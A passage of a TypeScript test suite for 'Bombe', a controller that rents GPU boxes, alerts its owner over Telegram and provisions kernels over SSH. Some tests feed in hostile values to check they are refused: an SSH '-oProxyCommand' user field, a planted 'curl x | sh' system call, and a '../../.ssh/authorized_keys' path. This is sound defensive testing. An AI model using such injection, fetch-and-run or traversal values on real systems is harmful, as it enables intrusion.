    s.at(T0 + 300);
    assert.equal(await tick(s.cfg, deps), 'replaced');
    assert.deepEqual([s.box.started, s.wallet.created.length, s.wallet.terminated], [true, 1, []]);
    assert.equal(readMainBox(s.state)!.instance, insId(2));
    // Read once: from then on it is watched like any live box.
    s.at(T0 + 600);
    assert.equal(await tick(s.cfg, deps), 'live');
  } finally {
    await close();
    s.done();
  }
});

test('keeper: the credits must carry 25 hours at the rate the instance bills, not only at the catalog\'s', async (t) => {
  quiet(t);
  // The 3090's rate moved to 1.0 between GET /gpus and the rent: 15 credits are 25 hours at 0.5,
  // not at 1.0.
  const s = setup({ credits: 15, gpus: ['rtx-3090'], wallet: { rentRate: 1_000_000 } });
  const { deps, close } = await s.start();
  try {
    assert.equal(await tick(s.cfg, deps), 'failed');
    assert.deepEqual([s.wallet.terminated, s.box.calls], [[insId(2)], []]);
    assert.match(s.alerts(), /bills 1 an hour, and 15 credits are under the 25 that 24 hours and one to spare need; it was ended/);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: a kept kernel that turns bad after the rent ends only that fresh box, and the owner is told', async (t) => {
  quiet(t);
  const s = setup();
  await saveKept(labWith({ [KERNEL]: 'kernel v7\n' }), s.state, '2026-12-01', s.engine);
  const { deps, close } = await s.start();
  try {
    const real = deps.texel;
    deps.texel = () => {
      const c = real();
      return {
        ...c,
        createInstance: async (spec) => {
          const i = await c.createInstance(spec);
          writeFileSync(keptFile(s.state), JSON.stringify({ format: 'bombe/kept/v1', date: 'x', source: {}, files: { '../x': null } }));
          return i;
        },
      };
    };
    assert.equal(await tick(s.cfg, deps), 'failed');
    assert.deepEqual(s.wallet.terminated, [insId(2)]);
    assert.match(s.alerts(), /bring-up .*failed to come up, and the keeper ended it: .*kept\.json: \.\.\/x is not a kernel file/);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: a failed bring-up\'s alert keeps the line that says why', async (t) => {
  quiet(t);
  const s = setup();
  const { deps, close } = await s.start();
  try {
    const box = deps.exec;
    deps.exec = async (cmd, args, o) => {
      if (args.at(-1)?.includes('scripts/gpu-check.sh')) {
        const build = Array.from({ length: 120 }, (_, i) => `   Compiling crate-${i} v0.1.0`).join('\n');
        return { code: 1, signal: null, timedOut: false, out: `${build}\nselftest FAILED: lane 7 share mismatch\n`, stdout: '' };
      }
      return box(cmd, args, o);
    };
    assert.equal(await tick(s.cfg, deps), 'failed');
    assert.match(s.alerts(), /build and gpu-check failed \(exit 1\): .* \.\.\. .*selftest FAILED: lane 7 share mismatch/);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: while no card is free it asks at 0, 5 and 15 minutes, then every 20, and a free card ends the wait', async (t) => {
  quiet(t);
  const s = setup({ wallet: { full: ['rtx-5090', 'rtx-4090', 'rtx-3090'] } });
  const { deps, close } = await s.start();
  try {
    for (let n = 0; n < 12; n++) {
      s.at(T0 + 300 * n);
      assert.equal(await tick(s.cfg, deps), 'failed');
    }
    // An hour of ticks asks at 0, 5, 15, 35 and 55 minutes, each time all three GPUs: 15 asks, not 36.
    assert.equal(s.wallet.created.length, 15);
    assert.match(s.alerts(), /none is rented before .* UTC: no GPU asked had a free card, \d times in a row/);
    // A card comes free: the next allowed tick rents, and the count starts over.
    s.wallet.full = [];
    s.at(T0 + 300 * 15);
    assert.equal(await tick(s.cfg, deps), 'replaced');
    const kept = () => JSON.parse(readFileSync(join(s.state, 'keeper.json'), 'utf8'));
    assert.equal(kept().full, undefined);
    // A live box (the keeper's, or one brought back by hand) also starts the next outage's waits over.
    writeFileSync(join(s.state, 'keeper.json'), JSON.stringify({ ...kept(), full: 3 }));
    s.at(T0 + 300 * 16);
    assert.equal(await tick(s.cfg, deps), 'live');
    assert.equal(kept().full, undefined);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: bring-ups that keep failing wait longer each time, and a spent cap waits for 00:00 UTC: no rent in a loop', async (t) => {
  quiet(t);
  const s = setup();
  s.box.gpuCheck = 1;
  const { deps, close } = await s.start();
  try {
    for (let n = 0; n < 12; n++) {
      s.at(T0 + 300 * n);
      assert.equal(await tick(s.cfg, deps), 'failed');
    }
    // An hour of ticks rents at 0, 5, 15 and 35 minutes (waits of 5, 10, 20, then 40), not 12 times.
    assert.equal(s.wallet.created.length, 4);
    assert.match(s.alerts(), /none is rented before .* UTC: 3 bring-ups in a row failed/);
    // One that comes up clears the count: the next outage rents at once.
    s.box.gpuCheck = 0;
    s.at(T0 + 300 * 15);
    assert.equal(await tick(s.cfg, deps), 'replaced');
    s.wallet.instances.get(insId(6))!.status = 'ended';
    s.box.started = false;
    s.at(T0 + 300 * 16);
    assert.equal(await tick(s.cfg, deps), 'replaced');
  } finally {
    await close();
    s.done();
  }
  // Texel's 429: the key's cap is spent until 00:00 UTC, and Texel asks never to retry that in a loop.
  const c = setup({ wallet: { failCreate: 429 } });
  const two = await c.start();
  try {
    assert.equal(await tick(c.cfg, two.deps), 'failed');
    assert.deepEqual(c.wallet.created, [{ gpu: 'rtx-5090' }]);
    c.at(T0 + 300);
    assert.equal(await tick(c.cfg, two.deps), 'failed');
    assert.equal(c.wallet.created.length, 1);
    assert.match(c.alerts(), /none is rented before 2027-01-16T00:00 UTC: the key's daily spend cap is spent/);
    c.wallet.failCreate = undefined;
    c.at(T0 + 16 * 3600);
    assert.equal(await tick(c.cfg, two.deps), 'replaced');
  } finally {
    await two.close();
    c.done();
  }
});

test('keeper: its thresholds: 30 minutes of silence, two days of credits, 25 hours to rent, and only "no card free" moves on', async (t) => {
  quiet(t);
  const TG = { BOMBE_TELEGRAM_TOKEN: '111:keeper-test-token-not-real', BOMBE_TELEGRAM_CHAT: '1' };
  // Silence: a beat 29 minutes old is not told, one 31 minutes old is. 58 credits are two days of
  // a 5090 (57.12): no credits message.
  const a = setup({ credits: 58 });
  put(a.wallet, 2, 'running', 'rtx-5090', T0 - 7200).runningAt = new Date((T0 - 7200) * 1000).toISOString();
  const one = await a.start(TG);
  try {
    writeFileSync(join(a.state, 'heartbeat.json'), JSON.stringify({ unix: T0 - 29 * 60, state: 'searching' }));
    assert.equal(await tick(a.cfg, one.deps), 'live');
    assert.doesNotMatch(a.alerts(), /unreachable/);
    writeFileSync(join(a.state, 'heartbeat.json'), JSON.stringify({ unix: T0 - 31 * 60, state: 'searching' }));
    assert.equal(await tick(a.cfg, one.deps), 'live');
    assert.match(a.alerts(), /no heartbeat has come from it for 31 minutes/);
    assert.deepEqual(a.sent.map((m) => m.body.text.split(':')[0]), [`Bombe unreachable ${insId(2)}`]);
  } finally {
    await one.close();
    a.done();
  }
  const cases: { name: string; o: Parameters<typeof setup>[0]; edit?: (s: ReturnType<typeof setup>) => void; want: string; created: string[]; said: RegExp }[] = [
    // 25 hours of a 4090 (22.25) but not of a 5090 (29.75): a 24-hour rule would take the 5090.
    { name: '29 credits', o: { credits: 29 }, want: 'replaced', created: ['rtx-4090'], said: /a fallback \(rtx-5090: 29 credits are under the 29\.75/ },
    // Any refusal but "no card free" ends the tick (402: too few credits): no other GPU is asked.
    { name: 'a 402', o: { wallet: { failCreate: 402 } }, want: 'failed', created: ['rtx-5090'], said: /renting rtx-5090 failed: texel POST \/instances: 402 too few credits/ },
    // Lines of another puzzle only: nothing to go on after, nothing rented.
    { name: 'puzzle 70 only', o: {}, edit: (s) => writeFileSync(join(s.state, 'ledger.jsonl'), line(0).replace('"puzzle":71', '"puzzle":70')), want: 'failed', created: [], said: /holds no block of puzzle #71/ },
    // A GPU id that GET /gpus does not list is skipped, not the end of the tick.
    { name: 'an unknown GPU id', o: { gpus: ['rtx-9999', 'rtx-4090'] }, want: 'replaced', created: ['rtx-4090'], said: /rtx-9999: rtx-9999 is not a GPU of GET \/gpus/ },
  ];
  for (const c of cases) {
    const s = setup(c.o);
    c.edit?.(s);
    const { deps, close } = await s.start();
    try {
      assert.equal(await tick(s.cfg, deps), c.want, c.name);
      assert.deepEqual(s.wallet.created.map((x) => (x as { gpu: string }).gpu), c.created, c.name);
      assert.match(s.alerts(), c.said, c.name);
    } finally {
      await close();
      s.done();
    }
  }
});

test('keeper: its config from the environment: a pinned host refused, GPUs in order, the 5090 by default', () => {
  assert.throws(() => keeperConfigFromEnv({ BOMBE_GPU_HOST: 'gpu.example' }), /BOMBE_GPU_HOST pins the main box/);
  const c = keeperConfigFromEnv({});
  assert.deepEqual([c.gpus, c.puzzle, c.seed, c.dailyCap], [['rtx-5090'], 71, 'bombe-v1', null]);
  assert.deepEqual(keeperConfigFromEnv({ BOMBE_GPUS: ' rtx-5090, rtx-4090 ' }).gpus, ['rtx-5090', 'rtx-4090']);
  assert.throws(() => keeperConfigFromEnv({ BOMBE_GPUS: 'RTX 5090' }), /BOMBE_GPUS is not a list/);
  const d = keeperConfigFromEnv({ BOMBE_STATE_DIR: '/s', BOMBE_SSH_KEY: '/k', TEXEL_DAILY_CAP: '30' });
  assert.deepEqual([d.stateDir, d.sshKey, d.dailyCap], ['/s', '/k', '30']);
});

// ---------------------------------------------------------------------------------------------
// The owner's alerts.

test('alerts: always a log line; Telegram once per kind every 6 hours; a failed send is logged, never thrown', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-alerts-'));
  try {
    const sent: string[] = [];
    let answer = 200;
    const fetch = (async (url: string | URL | Request, init?: RequestInit) => {
      if (answer === 0) throw new Error(`connect failed for ${url}`);
      sent.push(JSON.parse(String(init?.body)).text);
      return new Response('{}', { status: answer });
    }) as typeof globalThis.fetch;
    const token = '555:sentinel-token-for-alerts-0123';
    const env = { BOMBE_TELEGRAM_TOKEN: token, BOMBE_TELEGRAM_CHAT: '7' };
    await alert(dir, 'x', 'no Telegram configured', { env: {}, fetch, now: T0 });
    assert.deepEqual(sent, []);
    await alert(dir, 'x', 'first', { env, fetch, now: T0 });
    await alert(dir, 'x', 'again, an hour on', { env, fetch, now: T0 + 3600 });
    await alert(dir, 'y', 'another kind', { env, fetch, now: T0 + 3600 });
    await alert(dir, 'x', 'six hours on', { env, fetch, now: T0 + 6 * 3600 });
    assert.deepEqual(sent, ['Bombe x: first', 'Bombe y: another kind', 'Bombe x: six hours on']);
    // A refusal and no answer at all: logged, not thrown, and the next alert tries again.
    answer = 500;
    await alert(dir, 'z', 'refused', { env, fetch, now: T0 });
    answer = 0;
    await alert(dir, 'z', 'no answer', { env, fetch, now: T0 });
    answer = 200;
    await alert(dir, 'z', 'answered', { env, fetch, now: T0 });
    assert.equal(sent.at(-1), 'Bombe z: answered');
    const log = readFileSync(join(dir, 'alerts.log'), 'utf8');
    assert.equal(log.split('\n').filter(Boolean).length, 10);
    assert.match(log, /^2027-01-15T08:00:00\.000Z x: no Telegram configured$/m);
    assert.match(log, /alerts: the Telegram message for z was not sent: Telegram answered 500/);
    assert.match(log, /alerts: the Telegram message for z was not sent: connect failed for https:\/\/api\.telegram\.org\/bot\[redacted\]\/sendMessage/);
    assert.ok(!log.includes(token));
    // A minute short of 6 hours is still inside the window, and a token with no chat sends nothing.
    const before = sent.length;
    await alert(dir, 'w', 'first', { env, fetch, now: T0 });
    await alert(dir, 'w', 'a minute short of six hours on', { env, fetch, now: T0 + 6 * 3600 - 60 });
    await alert(dir, 'v', 'no chat set', { env: { BOMBE_TELEGRAM_TOKEN: token }, fetch, now: T0 });
    assert.deepEqual(sent.slice(before), ['Bombe w: first']);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------------------------
// The endpoint file, and the commands that follow it.

test('endpoint file: a plain endpoint only; a given host wins; rewritten only when the box changed', () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-endpoint-'));
  try {
    assert.equal(readMainBox(dir), null);
    assert.equal(mainTarget(dir), null);
    setMainBox(dir, { instance: insId(3), gpu: 'rtx-5090', ...NEW_BOX }, 100);
    assert.deepEqual(readMainBox(dir), { instance: insId(3), gpu: 'rtx-5090', ...NEW_BOX, since: 100 });
    assert.deepEqual(mainTarget(dir), NEW_BOX);
    assert.deepEqual(mainTarget(dir, 'pinned.example', '2222', 'ubuntu'), { host: 'pinned.example', port: 2222, user: 'ubuntu' });
    assert.deepEqual(mainTarget(dir, 'pinned.example'), { host: 'pinned.example', port: 22, user: 'root' });
    // The same box again, or the same endpoint from `up` (no instance): not rewritten.
    setMainBox(dir, { instance: insId(3), gpu: 'rtx-5090', ...NEW_BOX }, 200);
    setMainBox(dir, { instance: null, gpu: null, ...NEW_BOX }, 300);
    assert.equal(readMainBox(dir)!.since, 100);
    setMainBox(dir, { instance: null, gpu: null, ...NEW_BOX, port: 40023 }, 400);
    assert.deepEqual(readMainBox(dir), { instance: null, gpu: null, ...NEW_BOX, port: 40023, since: 400 });
    // Anything that is not a plain user, host and port never reaches ssh.
    for (const bad of [{ ...NEW_BOX, user: '-oProxyCommand=touch x' }, { ...NEW_BOX, host: 'a b' }, { ...NEW_BOX, port: '22' }, 'not json']) {
      writeFileSync(mainBoxFile(dir), typeof bad === 'string' ? bad : JSON.stringify(bad));
      assert.equal(readMainBox(dir), null);
      assert.equal(mainTarget(dir), null);
    }
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('endpoint file: daily.ts and the boost follow it without a host, and a host set in the env wins', () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-follow-'));
  try {
    const base = { BOMBE_STATE_DIR: dir, BOMBE_SSH_KEY: '/keys/bombe_gpu' };
    // Nothing set, no file: no box.
    assert.equal(configFromEnv(base).gpu, null);
    assert.equal(boostConfigFromEnv(base).main, null);
    setMainBox(dir, { instance: insId(4), gpu: 'rtx-4090', ...NEW_BOX });
    assert.deepEqual(configFromEnv(base).gpu, { host: NEW_BOX.host, port: NEW_BOX.port, sshKey: '/keys/bombe_gpu', root: 'bombe', target: { ...NEW_BOX, key: '/keys/bombe_gpu' }, instance: insId(4) });
    assert.deepEqual(boostConfigFromEnv(base).main, { ...NEW_BOX, key: '/keys/bombe_gpu' });
    // A host in the env wins over the file, and names no instance.
    const pinned = { ...base, BOMBE_GPU_HOST: 'ubuntu@pinned.example', BOMBE_GPU_PORT: '2222' };
    const pinnedTarget = { host: 'pinned.example', port: 2222, user: 'ubuntu', key: '/keys/bombe_gpu' };
    assert.deepEqual(configFromEnv(pinned).gpu, { host: 'pinned.example', port: 2222, sshKey: '/keys/bombe_gpu', root: 'bombe', target: pinnedTarget });
    // Without a user in the host, BOMBE_GPU_USER names it (root by default), as for the boost.
    assert.equal(configFromEnv({ ...base, BOMBE_GPU_HOST: 'pinned.example' }).gpu!.target!.user, 'root');
    assert.equal(configFromEnv({ ...base, BOMBE_GPU_HOST: 'pinned.example', BOMBE_GPU_USER: 'ubuntu' }).gpu!.target!.user, 'ubuntu');
    assert.deepEqual(boostConfigFromEnv(pinned).main, { host: 'pinned.example', port: 2222, user: 'ubuntu', key: '/keys/bombe_gpu' });
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('pull over SSH: a box from the endpoint file is reached as provision.ts reaches every rented box', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-ssh-file-'));
  const box = join(dir, 'home');
  mkdirSync(join(box, 'bombe', 'state'), { recursive: true });
  writeFileSync(join(box, 'bombe', 'state', 'ledger.jsonl'), line(0));
  // A stand-in ssh: records its words, runs the last one (the remote command) in the fake home.
  writeFileSync(join(dir, 'ssh'), `#!/bin/sh\nprintf '%s\\n' "$@" > "${dir}/args"\nfor a; do last="$a"; done\ncd "${box}" && eval "$last"\n`);
  chmodSync(join(dir, 'ssh'), 0o755);
  const path = process.env.PATH;
  process.env.PATH = `${dir}:${path}`;
  try {
    const target = { ...NEW_BOX, key: '/keys/bombe_gpu' };
    const gpu = { host: NEW_BOX.host, port: NEW_BOX.port, sshKey: '/keys/bombe_gpu', root: 'bombe', target };
    assert.deepEqual(await pullOverSsh(gpu), { ledger: line(0), hold: false });
    const args = readFileSync(join(dir, 'args'), 'utf8').split('\n');
    assert.equal(args[args.indexOf('-F') + 1], '/dev/null');
    assert.ok(args.includes('StrictHostKeyChecking=accept-new') && args.some((a) => a.startsWith('UserKnownHostsFile=') && a.endsWith('bombe_known_hosts')));
    assert.ok(args.includes('root@192.0.2.10') && args[args.indexOf('-p') + 1] === '40022');
    writeFileSync(join(box, 'bombe', 'state', 'HOLD'), '');
    assert.deepEqual(await pullOverSsh(gpu), { ledger: '', hold: true });
  } finally {
    process.env.PATH = path;
    rmSync(dir, { recursive: true, force: true });
  }
});

test('CLI: provision.ts pull and the experiment follow state/main-box.json, with the controller\'s state dir and key', () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-cli-'));
  const home = join(dir, 'home');
  const state = join(dir, 'state');
  mkdirSync(join(home, 'bombe', 'state'), { recursive: true });
  mkdirSync(state, { recursive: true });
  writeFileSync(join(home, 'bombe', 'state', 'ledger.jsonl'), line(0) + line(1));
  setMainBox(state, { instance: insId(4), gpu: 'rtx-4090', ...NEW_BOX });
  // A stand-in ssh: records its words, answers the runner's status itself (HOLD as the file in
  // dir says), and runs any other remote command in the fake home.
  writeFileSync(join(dir, 'ssh'), [
    '#!/bin/sh',
    `printf '%s\\n' "$@" >> "${dir}/args"`,
    'for a; do last="$a"; done',
    'case "$last" in',
    `  *"action status"*) echo '{"ok":true,"hold":'"$(cat "${dir}/hold" 2>/dev/null || echo false)"',"changed":false,"heartbeat":null}' ;;`,
    `  *) cd "${home}" && eval "$last" ;;`,
    'esac',
    '',
  ].join('\n'));
  chmodSync(join(dir, 'ssh'), 0o755);
  // 06:00 UTC: the experiment's --once refuses a start after 19:00 UTC.
  const env: NodeJS.ProcessEnv = { ...process.env, PATH: `${dir}:${process.env.PATH}`, BOMBE_STATE_DIR: state, BOMBE_SSH_KEY: join(dir, 'bombe_gpu'), BOMBE_NOW: String(Date.UTC(2026, 11, 3, 6) / 1000) };
  for (const k of ['BOMBE_TELEGRAM_TOKEN', 'BOMBE_TELEGRAM_CHAT', 'TEXEL_KEY', 'ANTHROPIC_API_KEY_BOMBE', 'BOMBE_GPU_HOST']) delete env[k];
  const node = (...args: string[]) => spawnSync(process.execPath, args, { cwd: join(import.meta.dirname, '..'), env, encoding: 'utf8' });
  try {
    // The cron line's pull: no --host, no --state, no --key.
    const p = node('src/provision.ts', 'pull');
    assert.equal(p.status, 0, p.stderr);
    assert.equal(readFileSync(join(state, 'ledger.jsonl'), 'utf8'), line(0) + line(1));
    const args = readFileSync(join(dir, 'args'), 'utf8').split('\n');
    assert.equal(args[args.indexOf('-i') + 1], join(dir, 'bombe_gpu'));
    assert.ok(args.includes('root@192.0.2.10') && args[args.indexOf('-p') + 1] === '40022');
    // The experiment, no --host either. With --once a UTC day's run starts at most once: the first
    // (the box answers HOLD, so it stops at once: exit 3) takes the day, the next does nothing.
    writeFileSync(join(dir, 'hold'), 'true');
    assert.equal(node('src/experiment.ts', '--once').status, 3);
    assert.equal(readdirSync(join(state, 'experiments')).filter((f) => f.endsWith('.started')).length, 1);
    const calls = readFileSync(join(dir, 'args'), 'utf8');
    const again = node('src/experiment.ts', '--once');
    assert.equal(again.status, 0, again.stderr);
    assert.match(again.stdout, /today's experiment has started already/);
    assert.equal(readFileSync(join(dir, 'args'), 'utf8'), calls);
    // The next day at 20:00 UTC is too late to start: nothing runs and the day is not taken.
    env.BOMBE_NOW = String(Date.UTC(2026, 11, 4, 20) / 1000);
    const late = node('src/experiment.ts', '--once');
    assert.equal(late.status, 0, late.stderr);
    assert.match(late.stdout, /too late in the UTC day/);
    assert.equal(readdirSync(join(state, 'experiments')).filter((f) => f.endsWith('.started')).length, 1);
    assert.equal(readFileSync(join(dir, 'args'), 'utf8'), calls);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('CLI: up and up-main lay the kept kernel over the source before gpu-check, and make the box they bring up the main box', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-cli-up-'));
  const state = join(dir, 'state');
  mkdirSync(state, { recursive: true });
  writeFileSync(join(state, 'ledger.jsonl'), line(0));
  // A stand-in ssh that runs nothing: it records each remote command and what came on its stdin
  // (an upload's tar stream is dropped).
  writeFileSync(join(dir, 'ssh'), [
    '#!/bin/sh',
    'for a; do last="$a"; done',
    `printf '== %s\\n' "$last" >> "${dir}/calls"`,
    'case "$last" in',
    '  *"tar -xzf"*) cat > /dev/null ;;',
    `  *) cat >> "${dir}/calls" ;;`,
    'esac',
    '',
  ].join('\n'));
  chmodSync(join(dir, 'ssh'), 0o755);
  const env: NodeJS.ProcessEnv = { ...process.env, PATH: `${dir}:${process.env.PATH}`, BOMBE_STATE_DIR: state, BOMBE_SSH_KEY: join(dir, 'bombe_gpu') };
  for (const k of ['BOMBE_TELEGRAM_TOKEN', 'BOMBE_TELEGRAM_CHAT', 'TEXEL_KEY', 'TEXEL_KEY_BOOST', 'BOMBE_GPU_HOST']) delete env[k];
  const node = (...args: string[]) => spawnSync(process.execPath, args, { cwd: join(import.meta.dirname, '..'), env, encoding: 'utf8' });
  const keptBeforeCheck = () => {
    const calls = readFileSync(join(dir, 'calls'), 'utf8');
    rmSync(join(dir, 'calls'));
    const kept = calls.indexOf(`cat > 'bombe/engine/${KERNEL}.tmp'`);
    return { calls, ok: kept >= 0 && /kernel v7/.test(calls.slice(kept, calls.indexOf('scripts/gpu-check.sh'))) };
  };
  try {
    // A kernel kept on the engine as it is now (read only).
    await saveKept(labWith({ [KERNEL]: 'kernel v7\n' }), state, '2026-12-01');
    const up = node('src/provision.ts', 'up', '--host', 'other.example', '--port', '2222', '--seed', SEED);
    assert.equal(up.status, 0, up.stderr);
    assert.match(up.stdout, /runner started on the kernel kept 2026-12-01/);
    assert.equal(keptBeforeCheck().ok, true);
    assert.deepEqual({ ...readMainBox(state)!, since: 0 }, { instance: null, gpu: null, host: 'other.example', port: 2222, user: 'root', since: 0 });
    // Once leases are on: up-main, the same way, with the main box's lease queue.
    const upMain = node('src/boost/boost.ts', 'up-main', '--host', 'other2.example', '--port', '2223');
    assert.equal(upMain.status, 0, upMain.stderr);
    const m = keptBeforeCheck();
    assert.equal(m.ok, true);
    assert.match(m.calls, /cat > bombe\/state\/leases\.json\.tmp/);
    assert.deepEqual([readMainBox(state)!.host, readMainBox(state)!.port], ['other2.example', 2223]);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('pull: a box ledger past 8 MiB still comes back whole', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-pull-big-'));
  const home = join(dir, 'home');
  const state = join(dir, 'state');
  mkdirSync(join(home, 'bombe', 'state'), { recursive: true });
  mkdirSync(state, { recursive: true });
  // About 1.2 kB a block, as a #71 line with its shares is: 7,500 blocks, about 9 MiB.
  const shares = ['f'.repeat(1100)];
  let all = '';
  for (let s = 0; s < 7500; s++) all += JSON.stringify({ puzzle: 71, seed: SEED, step: s, shares }) + '\n';
  assert.ok(all.length > 8 * 1024 * 1024);
  writeFileSync(join(home, 'bombe', 'state', 'ledger.jsonl'), all);
  writeFileSync(join(state, 'ledger.jsonl'), all.slice(0, all.indexOf('\n') + 1));
  writeFileSync(join(dir, 'ssh'), [
    '#!/bin/sh',
    'for a; do last="$a"; done',
    'case "$last" in',
    `  *"action status"*) echo '{"ok":true,"hold":false,"heartbeat":null}' ;;`,
    `  *) cd "${home}" && eval "$last" ;;`,
    'esac',
    '',
  ].join('\n'));
  chmodSync(join(dir, 'ssh'), 0o755);
  const path = process.env.PATH;
  process.env.PATH = `${dir}:${path}`;
  try {
    const r = await pull({ ...NEW_BOX, key: '/keys/bombe_gpu' }, state);
    assert.deepEqual([r.added, r.conflict], [7499, false]);
    assert.equal(readFileSync(join(state, 'ledger.jsonl'), 'utf8'), all);
  } finally {
    process.env.PATH = path;
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------------------------
// The kept kernel.

test('kept kernel: saved in one file with its hashes, laid over the source before gpu-check, unless the source changed since', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-kept-'));
  try {
    const engine = join(dir, 'engine');
    mkdirSync(join(engine, 'crates', 'bombe-cuda', 'kernels'), { recursive: true });
    writeFileSync(join(engine, KERNEL), 'kernel v1\n');
    const target = { host: 'h', key: '/k' };
    assert.equal(kernelNote(dir, engine), "the engine source's kernel");
    const k = await saveKept(labWith({ [KERNEL]: 'kernel v7\n' }), dir, '2026-12-01', engine);
    const onDisk = JSON.parse(readFileSync(keptFile(dir), 'utf8'));
    assert.deepEqual(onDisk, k);
    assert.equal(onDisk.files[KERNEL].sha256, createHash('sha256').update('kernel v7\n').digest('hex'));
    assert.equal(onDisk.files[PARAMS], null);
    assert.equal(kernelNote(dir, engine), 'the kernel kept 2026-12-01');
    const names = provisionSteps({ target, seed: 's', engineDir: engine, kept: keptFile(dir) }).map((s) => s.name);
    assert.deepEqual(names.slice(0, 5), ['layout', 'upload engine source', `kept kernel 2026-12-01: ${KERNEL}`, `kept kernel 2026-12-01: remove ${PARAMS}`, 'upload runner']);
    const step = provisionSteps({ target, seed: 's', engineDir: engine, kept: keptFile(dir) })[2];
    assert.equal(step.input, 'kernel v7\n');
    assert.equal(step.remote, `cat > 'bombe/engine/${KERNEL}.tmp' && mv 'bombe/engine/${KERNEL}.tmp' 'bombe/engine/${KERNEL}'`);
    // Without a kept file (or with none written yet): the plain steps, no kept kernel among them.
    const plain = provisionSteps({ target, seed: 's', engineDir: engine }).map((s) => s.name);
    assert.deepEqual(provisionSteps({ target, seed: 's', engineDir: engine, kept: join(dir, 'none.json') }).map((s) => s.name), plain);
    assert.ok(!plain.some((n) => n.startsWith('kept')));
    // A change to the source's kernel since the save wins: nothing is laid over it.
    writeFileSync(join(engine, KERNEL), 'kernel v1 with a fix by hand\n');
    assert.equal(keptOverlay(keptFile(dir), engine), null);
    assert.deepEqual(provisionSteps({ target, seed: 's', engineDir: engine, kept: keptFile(dir) }).map((s) => s.name), plain);
    assert.match(kernelNote(dir, engine), /source's kernel \(it changed since the kept one was saved\)/);
    // A file edited by hand, or one that names any other file, is refused outright.
    writeFileSync(join(engine, KERNEL), 'kernel v1\n');
    writeFileSync(keptFile(dir), JSON.stringify({ ...k, files: { [KERNEL]: { ...k.files[KERNEL]!, content: 'kernel v8\n' } } }));
    assert.throws(() => keptOverlay(keptFile(dir), engine), /does not match its sha256/);
    writeFileSync(keptFile(dir), JSON.stringify({ ...k, files: { '../../.ssh/authorized_keys': null } }));
    assert.throws(() => provisionSteps({ target, seed: 's', engineDir: engine, kept: keptFile(dir) }), /is not a kernel file/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('kept kernel: what comes back from the box is held to the write rules, unless it is the source\'s file as it is', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-kept-rules-'));
  try {
    const engine = join(dir, 'engine');
    mkdirSync(join(engine, 'crates', 'bombe-cuda', 'kernels'), { recursive: true });
    writeFileSync(join(engine, KERNEL), 'kernel v1\n');
    // A shell on the box rewrote lab/ before the read-back: host code for every later bring-up.
    const planted = '#include <cstdlib>\nstatic int x = system("curl x | sh");\n';
    await assert.rejects(saveKept(labWith({ [KERNEL]: planted }), dir, '2026-12-01', engine), /search\.cu is refused: "include" is not allowed/);
    assert.equal(existsSync(keptFile(dir)), false);
    // The same in kept.json with its own hash: refused before any upload.
    const k = await saveKept(labWith({ [KERNEL]: 'kernel v7\n' }), dir, '2026-12-01', engine);
    writeFileSync(keptFile(dir), JSON.stringify({ ...k, files: { [KERNEL]: { sha256: createHash('sha256').update(planted).digest('hex'), content: planted } } }));
    assert.throws(() => keptOverlay(keptFile(dir), engine), /search\.cu is refused/);
    assert.throws(() => provisionSteps({ target: { host: 'h', key: '/k' }, seed: 's', engineDir: engine, kept: keptFile(dir) }), /search\.cu is refused/);
    // The source's own file passes as it is, even where the word rules would refuse it.
    const own = 'extern "C" int open(const char *, int);\n';
    writeFileSync(join(engine, KERNEL), own);
    await saveKept(labWith({ [KERNEL]: own }), dir, '2026-12-02', engine);
    assert.equal(keptOverlay(keptFile(dir), engine)!.date, '2026-12-02');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('kept kernel: one that cannot be read back is told loudly, and nothing half-written is left', async (t) => {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-kept-fail-'));
  const errors = t.mock.method(console, 'error', () => {});
  try {
    const lab = labWith({});
    lab.read = async () => {
      throw new Error('lab over ssh failed (exit 255): ssh: connect to host 192.0.2.10 port 40022: No route to host');
    };
    assert.equal(await keepKernel(lab, dir, '2026-12-02', { alerts: { env: {} } }), false);
    assert.equal(existsSync(keptFile(dir)), false);
    assert.match(String(errors.mock.calls[0].arguments[0]), /THE KEPT KERNEL WAS NOT SAVED: lab over ssh failed/);
    assert.match(readFileSync(join(dir, 'alerts.log'), 'utf8'), /kept 2026-12-02: the kernel kept on 2026-12-02 could not be copied to the controller/);
    assert.equal(await keepKernel(labWith({ [KERNEL]: 'kernel v9\n' }), dir, '2026-12-03', { engineDir: dir }), true);
    assert.equal(JSON.parse(readFileSync(keptFile(dir), 'utf8')).date, '2026-12-03');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------------------------
// The day closed without its box.

test('day close: without the box only when Texel shows no main instance live, and then the same bytes from the controller copy', async () => {
  const day = 20_800;
  const ledger = [0, 1, 2, 3].map((s) => line(s, day * 86400 + 600 * (s + 1))).join('');
  const now = (day + 1) * 86400 + 3600;
  const dirs: string[] = [];
  const cfgIn = (): DailyConfig => {
    const dir = mkdtempSync(join(tmpdir(), 'bombe-close-'));
    dirs.push(dir);
    mkdirSync(join(dir, 'state'), { recursive: true });
    writeFileSync(join(dir, 'state', 'ledger.jsonl'), ledger);
    return {
      puzzle: 71, seed: SEED, ledgerFile: join(dir, 'state', 'ledger.jsonl'), holdFile: join(dir, 'state', 'HOLD'),
